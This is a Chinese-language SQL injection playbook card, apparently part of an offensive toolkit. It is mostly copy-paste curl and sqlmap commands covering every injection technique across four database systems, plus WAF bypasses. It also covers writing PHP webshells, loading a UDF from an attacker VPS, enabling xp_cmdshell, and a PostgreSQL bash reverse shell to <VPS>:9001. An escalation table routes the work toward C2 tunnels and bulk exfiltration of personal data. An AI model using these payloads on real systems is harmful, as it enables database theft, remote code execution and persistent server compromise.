---
name: sqli
description: >-
  参数进了 SQL 就用这张。触发：id/uid/nid/pid 加引号报错、`You have an error in your SQL syntax`、
  `ORA-00933`、`syntax error at or near`、报错/延时/`orderBy`/`sort` 参数可疑、导出与报表筛选条件可控、
  JSON body 里 key 参与排序（`{"sort":"id desc"}`）。产出：DBMS 与版本 + 技术类型（报错/布尔/时间/
  UNION/堆叠/OOB）+ 一条实测落地的原始请求。
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - sqli-sql-injection（六技矩阵与 DBMS 路由）
  - sqlmap-advanced（tamper 链、--technique、--os-shell、--second-url）
  - admin-export-template-sqli（导出/报表参数注入与模板导出点）
  - orm-json-key-sqli（JSON key 拼进查询、ORM 的 sort/filter 透传）
version: 1.0.0
---

# SQL 注入（六技 × 排序参数 × 落 shell）

## 一、触发信号

- 参数名像数据库字段：`id` `uid` `nid` `pid` `cid` `orderId` `page` `rows` `status` `type` `keyword` `q`。
- 排序/分页：`sort` `order` `orderBy` `sidx` `sord` `column`（AJAX 传列名 = 直接拼接，最容易漏）。
- 导出/报表：`/export`、`/report/down`、`/admin/*/export`、`exportTemplate`——筛选条件原样进后端 SQL。
- JSON body 里 key 参与拼接：`{"filter":{"name":"x"},"sort":"id desc","limit":1000}`（ORM 透传 sort/filter）。
- 报错文案：`You have an error in your SQL syntax`、`Microsoft OLE DB Provider for SQL Server`、`ORA-00933`、`syntax error at or near`、`SQLSTATE[42000]`、`unterminated quoted string`。
- 行为差异：加 `'` 后 500（其它参数 200）；`and 1=1` 与 `and 1=2` 条数不同；输入 `sleep` 后页面慢 5 s。

## 二、判据（四档，先定级再谈战果）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 命中任一条且同一 sink 独立复现：① 布尔——`1=1` 与 `1=2` 的 `size_download` 差 >10%，且 `1=3` 回落成 `1=2` 的样子；② 时间——baseline 取 5 次中位数 T，`sleep(5)` 三次都 ≥ T+4.5 s，`sleep(0)` ≤ T+1 s；③ 报错——错误文本带 DBMS 版本串；④ UNION——列数对齐后回显位输出 `concat(0x7e,user(),0x7e)`，改 payload 回显随之变；⑤ OOB——`<COLLAB>` 收到含查询结果的请求，改变查询内容回传随之变 | 参数名 + DBMS/版本 + 技术类型 + 原始请求 + 数值 |
| `unverified` | 只有 500/报错但错误不来自 DB；时间只慢过一次；UNION 列数没对齐 | 记证伪条件，不进报告 |
| `hint` | 参数结构异常（`sort` 吃 `id,1`、`id/**/desc`），无可复现差异 | 只进台账 |
| `false-positive` | WAF 统一拦截页；`1=1` 与 `1=2` 响应逐字节相同（已参数化）；通配来自 `LIKE` 业务逻辑 | 记排除原因 |

## 三、可直接粘贴的命令（`<TARGET>` `<VPS>` `<COLLAB>` 自行替换）

```bash
# 3.0 基线：不打基线的时间盲都是瞎猜
for i in 1 2 3 4 5; do curl -s -o /dev/null -m 20 -w '%{time_total} %{size_download} %{http_code}\n' '<TARGET>/?id=1'; done
```

### 3.1 报错（先定 DBMS）

```bash
curl -s -m 15 "<TARGET>/?id=1'" -w '\n%{http_code} %{size_download}\n'
curl -s -m 15 "<TARGET>/?id=1' and extractvalue(1,concat(0x7e,version(),0x7e))-- -"          # MySQL
curl -s -m 15 "<TARGET>/?id=1 and (select 1 from(select count(*),concat((select version()),floor(rand(0)*2))x from information_schema.tables group by x)a)-- -"
curl -s -m 15 "<TARGET>/?id=1 and 1=convert(int,@@version)-- -"                              # MSSQL
curl -s -m 15 "<TARGET>/?id=1' and 1=cast((select version()) as int)-- -"                    # PostgreSQL
curl -s -m 15 "<TARGET>/?id=1' and 1=utl_inaddr.get_host_name((select banner from v\$version where rownum=1))-- -"   # Oracle
```

### 3.2 布尔（用字节数做 oracle，别看状态码）

```bash
for p in "1' and '1'='1" "1' and '1'='2" "1' and '1'='3" "1 and 1=1" "1 and 1=2"; do
  printf '%-20s ' "$p"; curl -s -o /dev/null -m 15 -w '%{size_download} %{http_code}\n' --get --data-urlencode "id=$p" '<TARGET>/'
done
```

`1=2` 与 `1=3` 必须长得一样、`1=1` 与之明显不同，才算 confirmed。

### 3.3 时间盲（四 DBMS + 对照组 + 条件原子）

```bash
curl -s -o /dev/null -m 40 -w 'mysql_s5 %{time_total}\n' "<TARGET>/?id=1'%20and%20sleep(5)--%20-"
curl -s -o /dev/null -m 40 -w 'mysql_s0 %{time_total}\n' "<TARGET>/?id=1'%20and%20sleep(0)--%20-"
curl -s -o /dev/null -m 40 -w 'mssql_s5 %{time_total}\n' "<TARGET>/?id=1';WAITFOR%20DELAY%20'0:0:5'--%20-"
curl -s -o /dev/null -m 40 -w 'pg_s5    %{time_total}\n' "<TARGET>/?id=1'||pg_sleep(5)||'"
curl -s -o /dev/null -m 40 -w 'ora_s5   %{time_total}\n' "<TARGET>/?id=1'%20and%201=dbms_pipe.receive_message('a',5)--%20-"
curl -s -o /dev/null -m 40 -w 'cond     %{time_total}\n' \
  --get --data-urlencode "id=1' and if(substr(user(),1,1)='r',sleep(5),0)-- -" '<TARGET>/'
```

### 3.4 UNION（先二分列数，再让原结果为空）

```bash
for n in 1 2 3 4 5 8 10 15 20; do printf 'orderby %-3s ' $n; curl -s -o /dev/null -m 15 -w '%{http_code} %{size_download}\n' "<TARGET>/?id=1 order by $n-- -"; done
curl -s -m 15 "<TARGET>/?id=-1 union select 1,concat(0x7e,version(),0x7e),3,user(),database()-- -"
```

### 3.5 堆叠（MSSQL / PG / 多句柄 MySQL）

```bash
curl -s -m 20 --get --data-urlencode "id=1';EXEC sp_configure 'show advanced options',1;RECONFIGURE-- -" '<TARGET>/'
curl -s -m 25 --get --data-urlencode "id=1;CREATE TABLE zc(t text);COPY zc FROM PROGRAM 'id';SELECT * FROM zc;-- -" '<TARGET>/'
curl -s -m 20 "<TARGET>/?id=1;select pg_read_file('/etc/passwd')-- -"
```

### 3.6 OOB（回显与时间都被掐时的唯一解）

```bash
interactsh-client -v -o runs/oob-sqli.log                 # 取 <COLLAB>；收包侧 tcpdump -ni any 'udp port 53 or tcp port 80'
curl -s -m 20 "<TARGET>/?id=1' and (select load_file(concat('\\\\\\\\',(select hex(user())),'.<COLLAB>\\\\a')))-- -"   # MySQL/Windows UNC
curl -s -m 20 --get --data-urlencode "id=1';declare @q varchar(200);set @q='\\\\'+(select db_name())+'.<COLLAB>\\a';exec master.dbo.xp_dirtree @q,1,1;-- -" '<TARGET>/'   # MSSQL
curl -s -m 20 "<TARGET>/?id=1' and utl_http.request('http://<COLLAB>/'||(select banner from v\$version where rownum=1))='x'-- -"                                          # Oracle
curl -s -m 25 --get --data-urlencode "id=1;COPY (select '') TO PROGRAM 'curl http://<COLLAB>/$(id -u)';-- -" '<TARGET>/'                                                  # PG
```

### 3.7 `orderBy` / `sort` 单独测（白名单最容易漏的地方）

```bash
for v in 'id' 'id,1' 'id/**/desc' '(select 1)' '1' 'id;select 1'; do
  printf '%-14s ' "$v"; curl -s -o /dev/null -m 15 -w '%{http_code} %{size_download}\n' --get --data-urlencode "sort=$v" '<TARGET>/api/list'
done
curl -s -m 20 --get --data-urlencode "sort=(select 1 from (select sleep(5))a)" '<TARGET>/api/list'                                  # MySQL 时间盲
curl -s -m 20 --get --data-urlencode "sort=(case when (select substr(user(),1,1))='r' then id else name end)" '<TARGET>/api/list'   # MySQL 布尔
curl -s -m 20 --get --data-urlencode "sort=(case when (select substring(@@version,1,1))='M' then id else name end)" '<TARGET>/api/list'   # MSSQL
curl -s -m 20 -X POST '<TARGET>/api/list' -H 'Content-Type: application/json' \
  -d '{"sort":"id,(select 1 from (select sleep(5))a)","limit":10}'                                                                  # JSON key 拼接
```

判据：`id` 与 `id,1` 都 200 → 说明参数被直接拼接，继续上表达式；`id,1` 就 400/500 → 有白名单/参数化，记 `hint`。

### 3.8 写文件与 UDF / 命令执行（六技之外的上限）

```bash
curl -s "<TARGET>/?id=-1 union select 1,@@secure_file_priv,3-- -"                     # ① 判 FILE 权限与可写路径
curl -s "<TARGET>/?id=-1 union select 1,@@plugin_dir,@@version_compile_os-- -"
curl -s -G "<TARGET>/" --data-urlencode "id=-1 union select 1,'<?php @eval(\$_POST[1]);?>',3 into outfile '/var/www/html/x.php'-- -"   # ② 写马
curl -s -X POST '<TARGET>/x.php' -d '1=phpinfo();'
curl -s "<TARGET>/?id=-1 union select 1,@@general_log_file,3-- -"                     # ③ outfile 被禁 → 日志写（先记原值）
curl -s -G "<TARGET>/" --data-urlencode "id=1';set global general_log='on';-- -"
curl -s -G "<TARGET>/" --data-urlencode "id=1';set global general_log_file='/var/www/html/x.php';-- -"
curl -s -G "<TARGET>/" --data-urlencode "id=1';select '<?php system(\$_GET[c]);?>';-- -"
curl -s '<TARGET>/x.php?c=id'
curl -s "<VPS>/lib_mysqludf_sys.so" -o /tmp/udf.so                                    # ④ UDF：先落地 .so
curl -s -G "<TARGET>/" --data-urlencode "id=1';create function sys_eval returns string soname 'udf.so';-- -"
curl -s "<TARGET>/?id=-1 union select 1,sys_eval('id'),3-- -"
curl -s -G "<TARGET>/" --data-urlencode "id=1';EXEC sp_configure 'show advanced options',1;RECONFIGURE-- -"     # ⑤ MSSQL
curl -s -G "<TARGET>/" --data-urlencode "id=1';EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE-- -"
curl -s -G "<TARGET>/" --data-urlencode "id=1';EXEC xp_cmdshell 'whoami'-- -"
curl -s -G "<TARGET>/" --data-urlencode "id=1';DECLARE @o int;EXEC sp_OACreate 'wscript.shell',@o OUT;EXEC sp_OAMethod @o,'run',NULL,'cmd /c whoami>c:\\1.txt';-- -"   # xp_cmdshell 被删时
curl -s -m 25 --get --data-urlencode "id=1';COPY (select '') TO PROGRAM 'bash -c \"bash -i >& /dev/tcp/<VPS>/9001 0>&1\"';-- -" '<TARGET>/'   # ⑥ PG 反连
```

### 3.9 sqlmap 收口（原始请求最准，先 `-r`）

```bash
sqlmap -r req.txt -p id --batch --level=5 --risk=3 --dbms=mysql --technique=BEUSTQ -v 3 --tamper=space2comment,between,randomcase --random-agent
sqlmap -r req.txt -p sort --technique=T --time-sec=6 --current-db --current-user
sqlmap -r req.txt -p id --dbs --dump-all --exclude-sysdbs
sqlmap -r req.txt -p id --file-write=./x.php --file-dest=/var/www/html/x.php
sqlmap -r req.txt -p id --os-shell --dns-domain <COLLAB> --technique=U
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 后台账号口令（明文/哈希） | 实测浏览器登录，再打后台功能 | `credential-attack` → `authz/admin-panel-gate` |
| DB 账号 + FILE 权限 | 写马 → 冰蝎/哥斯拉入口 | `webshell-toolkit` |
| `xp_cmdshell` / `COPY PROGRAM` 回显 | 反连 + 稳定通道 | `command-injection` §3.5 → `tunnel-c2` |
| 全量用户表 / PII | 定量导出、去重、完整性核对 | `api-data-exfil`、`postexp/data-quality-verify` |
| 导出接口带注入 | 按导出模板拉全量 | 本卡 §3.7（导出模板已并入） |

## 五、常见假阴性（判成"没洞"最贵的几条）

1. **只测 `'` 与 `and 1=1`**：数字型 `id=1` 加引号根本进不去；顺序应是 `1 and 1=1` → `1'` → 加注释符 → `1 and sleep(5)`。
2. **`sort`/`orderBy` 用引号测**：排序位没有引号包裹，`'` 报的语法错是"多余引号"而不是注入失败；直接上 `(select ...)`、`case when`。
3. **时间盲不做对照**：服务器本就 3 s 慢查询，`sleep(5)` 到 5.2 s 就判命中；必须 `sleep(0)` 对照 + 三次复现。
4. **UNION 没对齐列数就判"不支持"**：先 `order by` 二分，再用 `id=-1` 让原查询为空；带 `limit 1` 的接口回显位会被吃掉。
5. **注释符被吃掉**：`-- -`、`--+`、`#`、`-- %20` 四版都试；MSSQL/PG 要 `-- `（带空格）。
6. **WAF 拦 `union select` 就判死**：`/*!50000union*/`、`union%0aselect`、`uNiOn SeLeCt`、`union(select` 与 tamper 链。
7. **只看 `total` 不看 `rows`**：布尔差异体现在行数而不是总数，只盯 `total` 会漏真洞。
8. **导出接口响应是 xlsx 二进制**：肉眼看不到回显 → 用时间盲与 OOB 判，不要宣称"无注入"。

## 六、清理与留痕

- MySQL：`set global general_log='off'` 并把 `general_log_file` 还原成 §3.8 记下的原值；`drop function sys_eval;`
- MSSQL：`EXEC sp_configure 'xp_cmdshell',0;RECONFIGURE;`、`EXEC sp_configure 'Ole Automation Procedures',0;RECONFIGURE;`；PG：`DROP TABLE IF EXISTS zc;`
- 删写的马 `rm -f /var/www/html/x.php` 后请求一次确认 404。
- 留痕 `runs/<ts>-sqli-<host>.md`：参数名、DBMS 与版本、技术类型、baseline 中位数、`sleep` 前后 `time_total`、`1=1`/`1=2` 的 `size_download`、原始请求全文（Yakit 可粘贴）、`<COLLAB>` record 时间戳。

## 七、与相邻卡的分工

本卡负责"证明注入 + 拿到数据/执行能力"。执行落地后的外带与反连归 `command-injection`；导出面的量化去重归 `api-data-exfil`；Mongo/Redis 查询注入归 `nosql-injection`；模板 `{{ }}` 与 SpEL/OGNL 归 `ssti` / `expression-language`；只判有没有洞、不做利用的活归 `vuln-scan` 角色。
